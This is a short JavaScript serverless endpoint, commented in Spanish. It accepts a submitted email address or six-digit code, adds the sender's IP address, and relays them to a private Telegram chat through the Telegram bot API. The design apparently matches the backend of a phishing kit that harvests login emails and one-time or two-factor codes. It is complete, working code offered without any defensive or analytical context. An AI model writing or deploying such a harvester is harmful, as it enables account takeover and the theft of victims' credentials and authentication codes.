export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  // Asegurar que el body esté parseado
  let body = req.body;
  if (typeof body === 'string') {
    try {
      body = JSON.parse(body);
    } catch (e) {
      body = {};
    }
  }

  const email = body?.email;
  const numero = body?.numero;

  const ip = req.headers['x-forwarded-for']?.split(',')[0]?.trim() ||
             req.headers['x-real-ip'] ||
             'IP desconocida';

  const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
  const CHAT_ID = process.env.CHAT_ID;

  if (!TELEGRAM_TOKEN || !CHAT_ID) {
    return res.status(500).json({ ok: false, error: 'Faltan variables' });
  }

  let mensaje = '';

  if (email && typeof email === 'string' && email.includes('@')) {
    mensaje = `📧 Nuevo email\n\nEmail: ${email}\nIP: ${ip}`;
  } else if (numero) {
    const code = String(numero).trim();
    if (/^\d{6}$/.test(code)) {
      mensaje = `🔢 Nuevo código de 6 dígitos\n\nCódigo: ${code}\nIP: ${ip}`;
    } else {
      return res.status(400).json({ ok: false, error: 'Código inválido' });
    }
  } else {
    return res.status(400).json({ ok: false, error: 'Sin datos' });
  }

  try {
    const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: mensaje
      })
    });

    const data = await response.json();

    if (data.ok) {
      return res.status(200).json({ ok: true });
    } else {
      return res.status(500).json({ ok: false, error: data.description || 'Error Telegram' });
    }
  } catch (error) {
    return res.status(500).json({ ok: false, error: error.message });
  }
}
